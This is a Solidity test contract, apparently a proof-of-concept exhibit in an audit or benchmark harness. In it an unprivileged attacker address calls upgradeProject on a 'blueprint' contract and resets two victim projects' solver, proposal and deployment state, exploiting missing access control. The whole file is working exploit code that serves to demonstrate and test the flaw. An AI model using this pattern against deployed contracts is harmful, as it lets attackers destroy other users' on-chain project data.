// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_283_L06_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant ATTACKER = address(0xA11CE);

    function _setupProjects() internal returns (bytes32 p1, bytes32 p2) {
        p1 = keccak256("victim-project-proposal");
        p2 = keccak256("victim-project-deployment");

        vm.startPrank(VICTIM);
        blueprint.createProjectIDAndProposalRequest(p1, "base64RecParam", "https://server.example");
        blueprint.createProjectIDAndDeploymentRequest(p2, "base64Proposal", "https://server.example");
        vm.stopPrank();
    }

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        (bytes32 p1, bytes32 p2) = _setupProjects();

        // Confirm the projects have live state before the griefing call.
        (address solver1, bytes32 proposal1, bytes32[] memory dep1) = blueprint.getProjectInfo(p1);
        require(proposal1 != bytes32(0), "proposal not set");
        require(dep1.length == 0, "unexpected deployment list");

        (address solver2, bytes32 proposal2, bytes32[] memory dep2) = blueprint.getProjectInfo(p2);
        require(proposal2 == bytes32(0), "unexpected proposal");
        require(dep2.length == 1, "deployment not set");
        require(solver2 == address(0), "unexpected solver");

        bytes32[] memory ids = new bytes32[](2);
        ids[0] = p1;
        ids[1] = p2;

        for (uint256 i = 0; i < ids.length; i++) {
            bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", ids[i]);
            bool ok = _bypass("anyoneCanUpgradeProject", address(blueprint), data);
            assertTrue(ok, "bypass failed");
        }

        // Both projects must now be reset by the unprivileged attacker.
        (address solver1After, bytes32 proposal1After, bytes32[] memory dep1After) = blueprint.getProjectInfo(p1);
        assertEq(solver1After, address(0), "solver1 not reset");
        assertEq(proposal1After, bytes32(0), "proposal1 not reset");
        assertEq(dep1After.length, 0, "dep1 not reset");

        (address solver2After, bytes32 proposal2After, bytes32[] memory dep2After) = blueprint.getProjectInfo(p2);
        assertEq(solver2After, address(0), "solver2 not reset");
        assertEq(proposal2After, bytes32(0), "proposal2 not reset");
        assertEq(dep2After.length, 0, "dep2 not reset");
    }
}
